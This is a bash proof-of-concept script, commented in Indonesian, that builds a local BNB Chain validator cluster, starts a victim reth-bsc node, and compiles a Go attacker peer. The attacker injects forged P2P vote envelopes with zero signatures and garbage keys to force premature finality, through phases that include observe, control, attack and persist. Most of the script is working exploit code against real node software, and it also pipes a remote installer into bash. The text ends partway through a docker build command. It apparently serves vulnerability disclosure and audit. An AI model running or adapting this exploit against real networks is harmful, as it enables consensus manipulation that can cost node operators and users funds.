#!/usr/bin/env bash
# ============================================================================
# poc.sh — ONE-SHOT PoC: Premature Finality via Unverified P2P Vote Injection
# Target   : reth-bsc (vote_pool.rs RC-1 + RC-2)
# Chain    : LOCALNET terisolasi — validator cluster via bnb-chain/node-deploy
# Topologi : validator (host, node-deploy) + victim reth-bsc (host bin / docker
#            --network host) + attacker Go (host binary). Semua di 127.0.0.1.
# Artefak  : poc-attack/audit-out/
# Usage    : ./poc.sh | ./poc.sh clean
# Exit     : 0 = premature finality terforge | 3 = tidak teramati | 1 = setup gagal
# Override : RETH_SRC, RETH_BIN, DEPLOY_DIR, GENESIS_JSON, VALIDATOR_ENODE, QUORUM,
#            VICTIM_RPC_PORT, ATTACK_PORT, OBSERVE/CONTROL/ATTACK/PERSIST_HEADS,
#            RETH_FORCE_DOCKER=1, CLUSTER_RESET=1
# ============================================================================
set -uo pipefail

WORKDIR="$PWD/poc-attack"
OUT="$WORKDIR/audit-out"
DEPLOY_DIR="${DEPLOY_DIR:-$WORKDIR/node-deploy}"
ATTACKER_BIN="$WORKDIR/attacker/attacker"
VICTIM_CTR=reth-victim
VICTIM_IMAGE=reth-bsc-poc
VICTIM_PID=""
ATTACK_PORT="${ATTACK_PORT:-31337}"
VICTIM_DATA="$WORKDIR/victim-data"

mkdir -p "$WORKDIR/attacker" "$OUT"

# PATH lengkap — semua subshell (make / bsc_cluster.sh / docker env) mewarisi.
export PATH="$HOME/.cargo/bin:$HOME/.foundry/bin:$HOME/.local/bin:/usr/local/go/bin:$PATH"

jnum() { # $1=url $2=tag -> block number int (atau -1)
  curl -s -m 3 -X POST -H 'Content-Type: application/json' \
    --data "{\"jsonrpc\":\"2.0\",\"method\":\"eth_getBlockByNumber\",\"params\":[\"$2\",false],\"id\":1}" \
    "$1" | python3 -c "
import sys,json
try:
    r=json.load(sys.stdin).get('result')
    print(int(r['number'],16) if r else -1)
except Exception:
    print(-1)" 2>/dev/null || echo -1
}
rpc_raw() { curl -s -m 3 -X POST -H 'Content-Type: application/json' --data "$1" "$2"; }
port_busy() { (exec 3<>"/dev/tcp/127.0.0.1/$1") 2>/dev/null && { exec 3>&-; return 0; } || return 1; }

stop_victim() {
  if [ -n "$VICTIM_PID" ]; then kill "$VICTIM_PID" 2>/dev/null; fi
  docker rm -f "$VICTIM_CTR" >/dev/null 2>&1
}

# ---------------------------------------------------------------- clean
if [ "${1:-}" = "clean" ]; then
  stop_victim
  if [ -d "$DEPLOY_DIR" ]; then
    ( cd "$DEPLOY_DIR" && bash ./bsc_cluster.sh stop ) >/dev/null 2>&1
    echo "[clean] validator cluster dihentikan (data .local tetap; CLUSTER_RESET=1 ./poc.sh untuk ulang)."
  fi
  echo "[clean] selesai."; exit 0
fi

# ---------------------------------------------------------------- [0/9] prereq + toolchain bootstrap
echo "[0/9] Prereq & toolchain bootstrap..."
for bin in git curl python3 jq node npm; do
  command -v $bin >/dev/null || { echo "FATAL: butuh $bin di host"; exit 1; }
done

# Go (attacker, create-validator, make geth) — install jika absen
if ! command -v go >/dev/null; then
  echo "    go tidak ada — menginstall Go 1.24..."
  GOARCH=$(uname -m); [ "$GOARCH" = "x86_64" ] && GOARCH=amd64 || GOARCH=arm64
  curl -sL "https://go.dev/dl/go1.24.1.linux-${GOARCH}.tar.gz" -o /tmp/go.tgz \
    && sudo rm -rf /usr/local/go && sudo tar -C /usr/local -xzf /tmp/go.tgz \
    || { echo "FATAL: instalasi go gagal"; exit 1; }
fi
go version | tee -a "$OUT/toolchain.log" >/dev/null || { echo "FATAL: go tidak tersedia"; exit 1; }

# Foundry (reset_genesis: forge install/build) — install jika absen
if ! command -v forge >/dev/null; then
  echo "    forge tidak ada — menginstall foundry (beberapa menit)..."
  curl -L https://foundry.paradigm.xyz 2>/dev/null | bash >>"$OUT/toolchain.log" 2>&1 || true
  command -v foundryup >/dev/null && foundryup >>"$OUT/toolchain.log" 2>&1 || true
fi
command -v forge >/dev/null || { echo "FATAL: forge tidak tersedia setelah bootstrap — lihat $OUT/toolchain.log"; exit 1; }

# Poetry (reset_genesis: poetry install/run) — install jika absen
if ! command -v poetry >/dev/null; then
  echo "    poetry tidak ada — menginstall via pip3 --user..."
  pip3 install --user poetry >>"$OUT/toolchain.log" 2>&1 || true
fi
command -v poetry >/dev/null || echo "    WARN: poetry absen — reset mungkin gagal di genesis generation"

# Build-essential untuk 'make geth' (bsc) — best effort
MISSING_BUILD=""
for pkg in make cmake gcc; do command -v $pkg >/dev/null || MISSING_BUILD="$MISSING_BUILD $pkg"; done
if [ -n "$MISSING_BUILD" ]; then
  echo "    menginstall build deps:$MISSING_BUILD"
  sudo apt-get update -qq >>"$OUT/toolchain.log" 2>&1 \
    && sudo apt-get install -y $MISSING_BUILD >>"$OUT/toolchain.log" 2>&1 \
    || echo "    WARN: apt install gagal — lihat $OUT/toolchain.log"
fi

# Lokasi source reth-bsc
RETH_SRC="${RETH_SRC:-}"
if [ -z "$RETH_SRC" ]; then
  for c in ../reth-bsc ./reth-bsc "$PWD/../reth-bsc" "$PWD"; do
    [ -f "$c/Cargo.toml" ] && [ -d "$c/src" ] && [ -f "$c/src/consensus/parlia/vote_pool.rs" ] && RETH_SRC="$c" && break
  done
fi
[ -n "$RETH_SRC" ] && [ -f "$RETH_SRC/Cargo.toml" ] || { echo "FATAL: source reth-bsc tidak ditemukan. Set RETH_SRC=/path/reth-bsc"; exit 1; }
RETH_SRC=$(cd "$RETH_SRC" && pwd)

RETH_BIN="${RETH_BIN:-}"
[ -z "$RETH_BIN" ] && [ -x "$RETH_SRC/target/release/reth-bsc" ] && RETH_BIN="$RETH_SRC/target/release/reth-bsc"
[ -z "$RETH_BIN" ] && [ -x "$RETH_SRC/target/maxperf/reth-bsc" ] && RETH_BIN="$RETH_SRC/target/maxperf/reth-bsc"

# [0b/9] Binary victim belum ada -> make build host (sekali, 10-40 menit).
if [ -z "$RETH_BIN" ] && [ "${RETH_FORCE_DOCKER:-0}" != "1" ]; then
  echo "    Binary victim belum ada — 'make build' host (log: $OUT/victim-make.log)"
  if ( cd "$RETH_SRC" && make build ) >"$OUT/victim-make.log" 2>&1 && [ -x "$RETH_SRC/target/release/reth-bsc" ]; then
    RETH_BIN="$RETH_SRC/target/release/reth-bsc"
    echo "    OK — binary victim: $RETH_BIN"
  else
    echo "    WARN: make build gagal — lanjut via docker build (log: $OUT/victim-make.log)"
  fi
fi
echo "    reth-bsc: $RETH_SRC  binary: ${RETH_BIN:-<docker build>}"

# ---------------------------------------------------------------- [1/9] attacker
cat > "$WORKDIR/attacker/go.mod" <<'EOF'
module bscreth-poc-attacker

go 1.21

require github.com/ethereum/go-ethereum v1.13.5
EOF

cat > "$WORKDIR/attacker/main.go" <<'EOF'
// PoC: Premature Finality via Unverified P2P Vote Injection (reth-bsc)
// Victim memanggil DIAL ke attacker (admin_addPeer) -> attacker = responder
// -> forkid-echo self-consistent by construction.
// Fase: OBSERVE -> CONTROL -> ATTACK -> PERSIST -> FORENSIC.
package main

import (
    "crypto/ecdsa"
    "crypto/rand"
    "encoding/hex"
    "encoding/json"
    "fmt"
    "math/big"
    "net/http"
    "os"
    "strconv"
    "strings"
    "sync"
    "time"

    "github.com/ethereum/go-ethereum/common"
    "github.com/ethereum/go-ethereum/crypto"
    "github.com/ethereum/go-ethereum/log"
    "github.com/ethereum/go-ethereum/p2p"
)

// ===== Wire types — field order = RLP field order (vote.rs; dikunci proto.rs reference vector) =====
type VoteData struct {
    SourceNumber uint64
    SourceHash   common.Hash
    TargetNumber uint64
    TargetHash   common.Hash
}
type VoteEnvelope struct {
    VoteAddress [48]byte // garbage — tidak pernah di-parse sebagai BLS point (RC-1)
    Signature   [96]byte // NOL — tidak pernah diverifikasi (RC-1)
    Data        VoteData
}
type votesPacket struct{ Votes []*VoteEnvelope } // RLP [[env...]] — wrapper 2 level
type capPacket struct {                          // RLP [version, extra] — paritas go-bsc
    ProtocolVersion uint64
    Extra           []byte
}
type forkID struct { // paritas RLP forkid.ID (EIP-2124): [Hash 32B, Next uint64]
    Hash [4]byte
    Next uint64
}
type ethStatus struct { // eth/68 status
    ProtocolVersion uint32
    NetworkID       uint64
    TD              *big.Int
    Head            common.Hash
    Genesis         common.Hash
    ForkID          forkID
}

func env(k, d string) string {
    if v := os.Getenv(k); v != "" {
        return v
    }
    return d
}
func envInt(k string, d int) int {
    if v := os.Getenv(k); v != "" {
        if n, err := strconv.Atoi(v); err == nil {
            return n
        }
    }
    return d
}

type blk struct {
    Number string `json:"number"`
    Hash   string `json:"hash"`
}

func (b *blk) num() int64 {
    if b == nil || b.Number == "" {
        return -1
    }
    n := new(big.Int)
    n.SetString(strings.TrimPrefix(b.Number, "0x"), 16)
    return n.Int64()
}

func rpcBlock(url, tag string) *blk {
    body, _ := json.Marshal(map[string]any{
        "jsonrpc": "2.0", "id": 1, "method": "eth_getBlockByNumber", "params": []any{tag, false},
    })
    resp, err := http.Post(url, "application/json", strings.NewReader(string(body)))
    if err != nil {
        return nil
    }
    defer resp.Body.Close()
    var out struct {
        Result *blk `json:"result"`
    }
    if json.NewDecoder(resp.Body).Decode(&out) != nil {
        return nil
    }
    return out.Result
}

func rpcCall(url, method string, params []any) (json.RawMessage, error) {
    body, _ := json.Marshal(map[string]any{"jsonrpc": "2.0", "id": 1, "method": method, "params": params})
    resp, err := http.Post(url, "application/json", strings.NewReader(string(body)))
    if err != nil {
        return nil, err
    }
    defer resp.Body.Close()
    var out struct {
        Result json.RawMessage `json:"result"`
    }
    if err := json.NewDecoder(resp.Body).Decode(&out); err != nil {
        return nil, err
    }
    return out.Result, nil
}

// ================= injector =================
type injector struct {
    mu            sync.Mutex
    rw            p2p.MsgReadWriter
    cancel        chan struct{}
    forgedAttack  map[[48]byte]bool
    forgedControl map[[48]byte]bool
    lastSyncSeen  int
    lastSyncHit   int
    armed         bool
    rpc, enode    string
}

func (inj *injector) isArmed() bool {
    inj.mu.Lock()
    defer inj.mu.Unlock()
    return inj.armed
}

// eth/68 responder — mirror status victim (forkid self-consistent by construction)
func (inj *injector) runEth(peer *p2p.Peer, rw p2p.MsgReadWriter) error {
    msg, err := rw.ReadMsg()
    if err != nil {
        return err
    }
    if msg.Code != 0x00 {
        msg.Discard()
        return fmt.Errorf("expected eth status, got %d", msg.Code)
    }
    var theirs ethStatus
    if err := msg.Decode(&theirs); err != nil {
        return err
    }
    ours := theirs
    ours.ProtocolVersion = 68
    if err := p2p.Send(rw, 0x00, &ours); err != nil {
        return err
    }
    log.Info("eth/68 status MIRRORED", "network", theirs.NetworkID)
    for { // drain announcements
        msg, err := rw.ReadMsg()
        if err != nil {
            return err
        }
        msg.Discard()
    }
}

// bsc/2: baca capability victim -> kirim capability -> baca sync-dump -> ARMED
func (inj *injector) run(peer *p2p.Peer, rw p2p.MsgReadWriter) error {
    cancel := make(chan struct{})
    inj.mu.Lock()
    inj.cancel = cancel
    inj.mu.Unlock()
    crw := &cancelRW{rw: rw, cancel: cancel}

    msg, err := crw.ReadMsg()
    if err != nil {
        return err
    }
    if msg.Code != 0x00 {
        msg.Discard()
        return fmt.Errorf("expected bsc capability, got %d", msg.Code)
    }
    msg.Discard()
    // stream.rs: version EXACT 2; extra raw [0x00]
    if err := p2p.Send(crw, 0x00, &capPacket{ProtocolVersion: 2, Extra: []byte{0x00}}); err != nil {
        return err
    }
    log.Warn("bsc/2 handshake ESTABLISHED — NOL autentikasi", "peer", peer.ID().TerminalString())

    // register_peer() -> sync_pending_votes_to_peer(): dump pool dikirim ke session baru
    if msg, err := crw.ReadMsg(); err == nil {
        if msg.Code == 0x01 {
            var pkt votesPacket
            if derr := msg.Decode(&pkt); derr == nil {
                inj.mu.Lock()
                inj.lastSyncSeen = len(pkt.Votes)
                hit := 0
                for _, v := range pkt.Votes {
                    if inj.forgedAttack[v.VoteAddress] || inj.forgedControl[v.VoteAddress] {
                        hit++
                    }
                }
                inj.lastSyncHit = hit
                inj.mu.Unlock()
                log.Info("sync-dump diterima dari victim", "votes", len(pkt.Votes), "attacker_hits", hit)
            }
        } else {
            msg.Discard()
        }
    }

    inj.mu.Lock()
    inj.rw = rw
    inj.armed = true
    inj.mu.Unlock()

    for {
        msg, err := crw.ReadMsg()
        if err != nil {
            inj.mu.Lock()
            inj.rw, inj.armed = nil, false
            inj.mu.Unlock()
            return err
        }
        msg.Discard() // broadcast vote victim — drain
    }
}

type cancelRW struct {
    rw     p2p.MsgReadWriter
    cancel <-chan struct{}
}

func (c *cancelRW) ReadMsg() (p2p.Msg, error) {
    type res struct {
        m p2p.Msg
        e error
    }
    ch := make(chan res, 1)
    go func() { m, e := c.rw.ReadMsg(); ch <- res{m, e} }()
    select {
    case r := <-ch:
        return r.m, r.e
    case <-c.cancel:
        return p2p.Msg{}, fmt.Errorf("cancelled for forensic reconnect")
    }
}
func (c *cancelRW) WriteMsg(m p2p.Msg) error { return c.rw.WriteMsg(m) }

// SATU envelope per packet — handle_votes_broadcast() hanya meng-ingest elemen pertama.
func (inj *injector) send(v *VoteEnvelope) error {
    inj.mu.Lock()
    rw := inj.rw
    inj.mu.Unlock()
    if rw == nil {
        return fmt.Errorf("no bsc session")
    }
    return p2p.Send(rw, 0x01, &votesPacket{Votes: []*VoteEnvelope{v}})
}

func ensureArmed(rpc, enode string, inj *injector, timeout time.Duration) bool {
    deadline := time.Now().Add(timeout)
    for time.Now().Before(deadline) {
        if inj.isArmed() {
            return true
        }
        if r, err := rpcCall(rpc, "admin_addPeer", []any{enode}); err != nil {
            log.Warn("admin_addPeer ERROR", "err", err)
        } else {
            log.Info("admin_addPeer", "result", string(r))
        }
        time.Sleep(700 * time.Millisecond)
    }
    return inj.isArmed()
}

type headObs struct{ headNum, finNum int64 }

func watchHeads(rpc string, count int, inject bool, quorum int, wrongTarget bool, inj *injector, tag string) (obs []headObs, forged, late int) {
    var lastHash string
    for len(obs) < count {
        head := rpcBlock(rpc, "latest")
        if head == nil || head.Hash == lastHash || head.num() < 2 {
            time.Sleep(200 * time.Millisecond)
            continue
        }
        lastHash = head.Hash
        n := head.num()
        before := int64(-1)
        if b := rpcBlock(rpc, "finalized"); b != nil {
            before = b.num()
        }

        if inject {
            if !inj.isArmed() { // watchdog re-arm
                _, _ = rpcCall(inj.rpc, "admin_addPeer", []any{inj.enode})
                time.Sleep(1200 * time.Millisecond)
            }
            target := common.HexToHash(head.Hash) // dibaca LIVE dari state victim
            var book map[[48]byte]bool
            if wrongTarget { // kontrol negatif: bucket yang tak pernah dibaca
                book = inj.forgedControl
                var junk [32]byte
                for i := range junk {
                    junk[i] = byte(int(n)*7 + i)
                }
                target = common.Hash(junk)
            } else {
                book = inj.forgedAttack
            }
            for i := 0; i < quorum; i++ {
                var addr [48]byte
                rand.Read(addr[:]) // BLS pubkey garbage
                book[addr] = true
                if err := inj.send(&VoteEnvelope{
                    VoteAddress: addr,
                    Signature:   [96]byte{}, // NOL
                    Data: VoteData{
                        SourceNumber: uint64(n - 1), // steady state: justified == head-1
                        SourceHash:   common.Hash{}, // filter TIDAK memeriksa source_hash (RC-2)
                        TargetNumber: uint64(n),
                        TargetHash:   target,
                    },
                }); err != nil {
                    log.Warn("inject failed", "phase", tag, "err", err)
                    break
                }
            }
        }

        // Window: sampai head baru ATAU finality melompat ATAU timeout.
        // Premature = finalized mencapai n-1 SELAGU head masih n
        // (organik BEP-126: finalized = head-2; n-1 baru organik setelah blok n+1 mendarat).
        after := before
        forgedThis, lateThis := false, false
        deadline := time.Now().Add(8 * time.Second)
        for time.Now().Before(deadline) {
            time.Sleep(120 * time.Millisecond)
            cur := rpcBlock(rpc, "latest")
            f := int64(-1)
            if b := rpcBlock(rpc, "finalized"); b != nil {
                f = b.num()
            }
            if inject && f == n-1 && before < n-1 {
                if cur != nil && cur.Hash == head.Hash {
                    forgedThis = true // PREMATURE — sebelum blok berikutnya
                } else {
                    lateThis = true // tercapai tapi setelah head bergerak = organik
                }
                after = f
                break
            }
            after = f
            if cur != nil && cur.Hash != head.Hash {
                break
            }
        }
        if forgedThis {
            forged++
        }
        if lateThis {
            late++
        }
        obs = append(obs, headObs{n, before})
        log.Info("window", "phase", tag, "head", n, "fin_before", before, "fin_after", after,
            "premature_forged", forgedThis, "late_or_organic", lateThis)
    }
    return
}

func main() {
    rpc := env("VICTIM_RPC", "http://127.0.0.1:8545")
    quorum := envInt("QUORUM", 21)
    advertise := env("ADVERTISE_IP", "127.0.0.1")
    port := envInt("LISTEN_PORT", 30304)
    observeHeads := envInt("OBSERVE_HEADS", 6)
    controlHeads := envInt("CONTROL_HEADS", 3)
    attackHeads := envInt("ATTACK_HEADS", 6)
    persistHeads := envInt("PERSIST_HEADS", 8)

    var key *ecdsa.PrivateKey
    if hk := os.Getenv("ATTACKER_KEY"); hk != "" {
        b, _ := hex.DecodeString(hk)
        key, _ = crypto.ToECDSA(b)
    } else {
        key, _ = crypto.GenerateKey()
    }
    pub := crypto.FromECDSAPub(&key.PublicKey)[1:]
    enode := fmt.Sprintf("enode://%s@%s:%d", hex.EncodeToString(pub), advertise, port)
    fmt.Println("ATTACKER STARTED")
    log.Root().SetHandler(log.StreamHandler(os.Stderr, log.TerminalFormat(false)))
    fmt.Println("ENODE:", enode)
    fmt.Println("ENODE:", enode)

    inj := &injector{
        forgedAttack:  map[[48]byte]bool{},
        forgedControl: map[[48]byte]bool{},
        rpc:           rpc,
        enode:         enode,
    }
    srv := &p2p.Server{Config: p2p.Config{
        PrivateKey: key, MaxPeers: 16, NoDiscovery: true,
        ListenAddr: fmt.Sprintf(":%d", port),
        Protocols: []p2p.Protocol{
            {Name: "eth", Version: 68, Length: 17, Run: inj.runEth},
            {Name: "bsc", Version: 2, Length: 4, Run: inj.run},
        },
    }}
    if err := srv.Start(); err != nil {
        panic(err)
    }
    defer srv.Stop()

    if !ensureArmed(rpc, enode, inj, 120*time.Second) {
        fmt.Println("FAILED: bsc/2 session tidak terbentuk — cek VICTIM_RPC / ADVERTISE_IP / port"); os.Exit(1)
    }
    fmt.Println("ARMED:", quorum)

    log.Warn("=== FASE 1: OBSERVE (normal flow — LOGIC_GATE_4) ===")
    obs, _, _ := watchHeads(rpc, observeHeads, false, 0, false, inj, "observe")
    moved := false
    for i := 1; i < len(obs); i++ {
        if obs[i].finNum > obs[i-1].finNum {
            moved = true
        }
    }
    if moved {
        log.Warn("CHECKPOINT-1 OK — finality organik bergerak; window steady-state TERBUKA")
    } else {
        log.Warn("CHECKPOINT-1 GAGAL — finality organik tidak bergerak (validator tidak vote?). Keterbatasan setup, BUKAN refute temuan (bukti engine: unit test in-tree + source).")
    }

    log.Warn("=== FASE 2: CONTROL (target_hash acak — harus no-op) ===")
    _, ctlForged, _ := watchHeads(rpc, controlHeads, true, quorum, true, inj, "control")
    if ctlForged == 0 {
        log.Warn("NEGATIVE CONTROL OK — vote target salah tidak mengubah finality")
    } else {
        log.Error("ANOMALI CONTROL — finality berubah tanpa target_hash valid")
    }

    log.Warn("=== FASE 3: ATTACK (quorum envelope garbage per head, 0 signature valid) ===")
    ensureArmed(rpc, enode, inj, 10*time.Second)
    _, atkForged, atkLate := watchHeads(rpc, attackHeads, true, quorum, false, inj, "attack")
    if atkForged > 0 {
        log.Error(">>> PREMATURE FINALITY FORGED <<<",
            "windows_forged", atkForged, "of", attackHeads,
            "votes_per_head", quorum, "valid_bls_signatures", 0)
    } else {
        log.Warn("TIDAK ada forge prematur teramati", "late_only", atkLate,
            "note", "window tertutup / CHECKPOINT-1 gagal")
    }

    log.Warn("=== FASE 4: PERSIST (injeksi DIHENTIKAN — poison dibaca ulang import-path?) ===")
    per, _, _ := watchHeads(rpc, persistHeads, false, 0, false, inj, "persist")
    vals := []int64{}
    for _, o := range per {
        vals = append(vals, o.finNum)
    }
    flap := false
    for i := 1; i < len(vals); i++ {
        if vals[i] < vals[i-1] {
            flap = true
        }
    }
    log.Warn("PERSIST RESULT", "finalized_sequence", vals, "flapping", flap,
        "note", "flapping = finality view inkonsisten antar-FCU (poison vs snapshot)")

    log.Warn("=== FASE 5: FORENSIC (drop session -> re-add -> baca sync-dump victim) ===")
    inj.mu.Lock()
    if inj.cancel != nil {
        close(inj.cancel)
    }
    inj.mu.Unlock()
    time.Sleep(2 * time.Second)
    found := false
    for i := 0; i < 40 && !found; i++ {
        if r, err := rpcCall(rpc, "admin_addPeer", []any{enode}); err != nil {
            log.Warn("admin_addPeer ERROR", "err", err)
        } else {
            log.Info("admin_addPeer", "result", string(r))
        }
        time.Sleep(700 * time.Millisecond)
        inj.mu.Lock()
        seen, hit, armed := inj.lastSyncSeen, inj.lastSyncHit, inj.armed
        inj.mu.Unlock()
        if armed && seen > 0 {
            log.Error(">>> VICTIM RETRANSMISI ENVELOPE TAK-TERVERIFIKASI (BUKTI WIRE) <<<",
                "votes_disinkronkan", seen, "attacker_envelope_hits", hit,
                "note", "sync_pending_votes_to_peer menyiarkan ulang isi pool (termasuk vote sampah) ke peer baru")
            found = true
        }
    }
    if !found {
        log.Warn("forensic: sync-dump tidak diterima (pool kosong / reconnect gagal)")
    }

    if atkForged > 0 {
        os.Exit(0)
    }
    os.Exit(3)
}
EOF
echo "[1/9] Build attacker (go build, host)..."
( cd "$WORKDIR/attacker" && go mod tidy && go build -o attacker . ) >"$OUT/attacker-build.log" 2>&1 \
  || { echo "FATAL: build attacker gagal — lihat $OUT/attacker-build.log"; exit 1; }

# ---------------------------------------------------------------- [2/9] node-deploy + auto-fix upstream
if [ ! -d "$DEPLOY_DIR" ]; then
  git clone --depth 1 https://github.com/bnb-chain/node-deploy.git "$DEPLOY_DIR" \
    || { echo "FATAL: clone node-deploy gagal"; exit 1; }
fi

# --- Genesis surgery: samakan konstruktor header genesis geth <-> reth ---
# reth menyertakan field post-merge di header genesis; geth meng-omit.
# Suntik nilai field + aktifkan fork di genesis ts -> header identik -> hash identik.
ensure_genesis_surgery() {
  [ -f "$DEPLOY_DIR/bsc_cluster.sh" ] || return 0
  cat > "$DEPLOY_DIR/genesis_surgery.py" <<'SURGEOF'
import json, os, re, sys, time
p = sys.argv[1]
deploy = os.path.dirname(os.path.dirname(os.path.abspath(p)))
g = json.load(open(p)); cfg = g.setdefault("config", {})
ft = None
try:
    m = re.search(r"passedHardforkTime\s+(\d+)",
                  open(os.path.join(deploy, ".local/node0/hardforkTime.txt")).read())
    if m: ft = int(m.group(1))
except Exception:
    pass
if ft is None: ft = int(time.time()) + 40
for k in list(cfg.keys()):
    if k.endswith("Time"):
        cfg[k] = 0
json.dump(g, open(p, "w"), indent=2)
open(os.path.join(deploy, ".genesis-surgery-v5only"), "w").write(str(ft))
print("[genesis_surgery v5only] ft=%d" % ft)

SURGEOF
  if ! grep -q "patch_genesis_for_reth" "$DEPLOY_DIR/bsc_cluster.sh"; then
    python3 - "$DEPLOY_DIR/bsc_cluster.sh" <<'INJEOF'
import sys, pathlib
p = pathlib.Path(sys.argv[1]); s = p.read_text()
wrapper = 'function patch_genesis_for_reth() {\n    python3 "${workspace}/genesis_surgery.py" "${workspace}/genesis/genesis.json"\n}\n'
s = s.replace("sleepAfterStart=10", "sleepAfterStart=10\n" + wrapper, 1)
s = s.replace("    prepare_config\n", "    prepare_config\n    patch_genesis_for_reth\n", 1)
p.write_text(s)
print("[surgery] wrapper ter-inject ke bsc_cluster.sh (after prepare_config, before initNetwork)")
INJEOF
  fi
}

# Auto-fix node-deploy (idempotent — clone baru membawa balik bug upstream):
fix_node_deploy() {
  [ -f "$DEPLOY_DIR/bsc_cluster.sh" ] || return 0
  # (1) first-run: 'xargs kill' tanpa PID -> usage error -> set -e mati
  sed -i 's/xargs kill/xargs -r kill/' "$DEPLOY_DIR/bsc_cluster.sh"
  # (2) forge versi baru gagal checkout forge-std v1.7.3 (submodule ds-test) -> git clone manual
  sed -i 's|forge install --no-git foundry-rs/forge-std@v1.7.3|git clone --depth 1 --branch v1.7.3 https://github.com/foundry-rs/forge-std lib/forge-std|' "$DEPLOY_DIR/bsc_cluster.sh"
  # (3) bin/geth tidak dibundel di repo -> build dari source saat reset
  if [ ! -x "$DEPLOY_DIR/bin/geth" ]; then
    sed -i 's/useLatestBscClient=false/useLatestBscClient=true/' "$DEPLOY_DIR/.env" 2>/dev/null || true
  fi
}
fix_node_deploy
ensure_genesis_surgery

echo "[2/9] node-deploy: install deps + build create-validator..."
( pip3 install -r "$DEPLOY_DIR/requirements.txt" ) >"$OUT/deploy-prereq.log" 2>&1 || echo "    WARN: pip3 install gagal — lihat $OUT/deploy-prereq.log"
( cd "$DEPLOY_DIR/create-validator" && go build ) >>"$OUT/deploy-prereq.log" 2>&1 || echo "    WARN: build create-validator gagal (non-fatal)"

if [ -z "${CLUSTER_RESET:-}" ] && pgrep -f "node-deploy/.local/node" >/dev/null 2>&1 && [ -f "$DEPLOY_DIR/genesis/genesis.json" ] && [ -f "$DEPLOY_DIR/.genesis-surgery-v5only" ]; then
  echo "    Validator cluster sudah berjalan + genesis ada — SKIP reset (force ulang: CLUSTER_RESET=1)"
else
  echo "    bsc_cluster.sh reset — genesis + build geth + start 3 validator (15-40 menit pertama kali)..."
  ( cd "$DEPLOY_DIR" && bash ./bsc_cluster.sh reset ) >"$OUT/deploy-reset.log" 2>&1 \
    || { echo "FATAL: bsc_cluster.sh reset gagal — tail log:"; tail -30 "$OUT/deploy-reset.log"; exit 1; }
fi

# ---------------------------------------------------------------- [3/9] discovery adaptif
echo "[3/9] Discovery: genesis + enode validator + quorum..."
collect_enodes() {
  # (1) StaticNodes config.toml — nodekey fix di keys/ => enode stabil lintas reset
  local found
  found=$(grep -rhoE "enode://[0-9a-f]{128}@[0-9.]+:[0-9]+" \
    "$DEPLOY_DIR"/.local/node*/config.toml 2>/dev/null | sort -u)
  [ -n "$found" ] && { echo "$found"; return 0; }
  # (2) fallback: RPC admin_nodeInfo (validator hidup)
  local p e
  for p in 8545 8547 8549; do
    e=$(curl -s -m 2 -X POST -H 'Content-Type: application/json' \
      --data '{"jsonrpc":"2.0","method":"admin_nodeInfo","params":[],"id":1}' \
      "http://127.0.0.1:$p" 2>/dev/null | jq -r '.result.enode // empty' 2>/dev/null)
    [ -n "$e" ] && echo "$e"
  done | sort -u
}
GENESIS_JSON="${GENESIS_JSON:-}"
ENODES=()
for i in $(seq 1 120); do
  if [ -z "$GENESIS_JSON" ]; then
    GENESIS_JSON=$(find "$DEPLOY_DIR" -maxdepth 6 -name 'genesis.json' -not -path '*node_modules*' -not -path '*.git*' 2>/dev/null \
      | python3 -c "
import sys
fs=[l.strip() for l in sys.stdin if l.strip()]
fs.sort(key=lambda p: __import__('os.path').path.getmtime(p), reverse=True)
print(fs[0] if fs else '')" 2>/dev/null || true)
  fi
  mapfile -t ENODES < <(collect_enodes)
  echo "    [discovery ${i}] genesis=${GENESIS_JSON:+OK} enodes=${#ENODES[@]}"
  [ -n "$GENESIS_JSON" ] && { [ "${#ENODES[@]}" -ge 1 ] || [ -n "${VALIDATOR_ENODE:-}" ]; } && break
  sleep 5
done
[ -n "$GENESIS_JSON" ] && [ -f "$GENESIS_JSON" ] \
  || { echo "FATAL: genesis.json tidak ditemukan. Set GENESIS_JSON=/path manual."; exit 1; }
if [ "${#ENODES[@]}" -eq 0 ]; then
  if [ -n "${VALIDATOR_ENODE:-}" ]; then
    ENODES=("$VALIDATOR_ENODE")
  else
    echo "FATAL: enode validator tidak ditemukan. Set VALIDATOR_ENODE=enode://...@127.0.0.1:<port> manual."; exit 1
  fi
fi
N=${#ENODES[@]}
if [ -z "${QUORUM:-}" ]; then
  QUORUM=$(python3 -c "import math;print(math.ceil(2*$N/3))")
fi
echo "    genesis : $GENESIS_JSON"
echo "    enode[0]: ${ENODES[0]%%\?*}"
echo "    validator(N)=$N -> QUORUM=$QUORUM"

VICTIM_RPC_PORT="${VICTIM_RPC_PORT:-}"
if [ -z "$VICTIM_RPC_PORT" ]; then
  for p in 8546 8548 8550 8600 8601 8602; do
    if ! port_busy "$p"; then VICTIM_RPC_PORT=$p; break; fi
  done
fi
[ -n "$VICTIM_RPC_PORT" ] || { echo "FATAL: tidak ada port RPC bebas"; exit 1; }
VICTIM_RPC="http://127.0.0.1:$VICTIM_RPC_PORT"
echo "    victim RPC: $VICTIM_RPC (victim p2p 30403, attacker p2p $ATTACK_PORT)"

TRUSTED=()
for e in "${ENODES[@]}"; do TRUSTED+=(--trusted-peers "$e"); done
RUST_LOG_VAL="info,net=debug,bsc_protocol=debug,bsc::vote_pool=trace,bsc::block_import=debug,bsc::registry=debug"

# ---------------------------------------------------------------- [4/9] victim start
echo "[4/9] Start VICTIM (reth-bsc)..."
stop_victim
rm -rf "$VICTIM_DATA"
if [ -n "$RETH_BIN" ]; then
  echo "    mode host-binary: $RETH_BIN"
  RUST_LOG="$RUST_LOG_VAL" nohup "$RETH_BIN" node \
    --chain "$GENESIS_JSON" --datadir "$VICTIM_DATA" \
    --port 30403 --discovery.port 30404 --nat none \
    --http --http.addr 127.0.0.1 --http.port "$VICTIM_RPC_PORT" \
    --http.api eth,net,web3,admin \
    "${TRUSTED[@]}" >"$OUT/victim.log" 2>&1 &
  VICTIM_PID=$!
else
  echo "    mode docker (build Dockerfile resmi reth-bsc; 20-60 menit pertama kali)..."
  # Jaga context build tetap kecil (poc-attack berisi chaindata + clone bsc ratusan MB)
  if ! grep -q "^poc-attack" "$RETH_SRC/.dockerignore" 2>/dev/null; then
    printf '\n# --- poc.sh: keep build context small ---\npoc-attack\ntarget\n.git\ndist\ndiag\n' >> "$RETH_SRC/.dockerignore"
  fi
  docker build -t "$VICTIM_IMAGE" \
    --build-arg BUILD_PROFILE=release \
    --build-arg FEATURES="${RETH_FEATURES:-jemalloc,asm-keccak}" \
    "$RETH_SRC" >"$OUT/victim-build.log" 2>&1 \
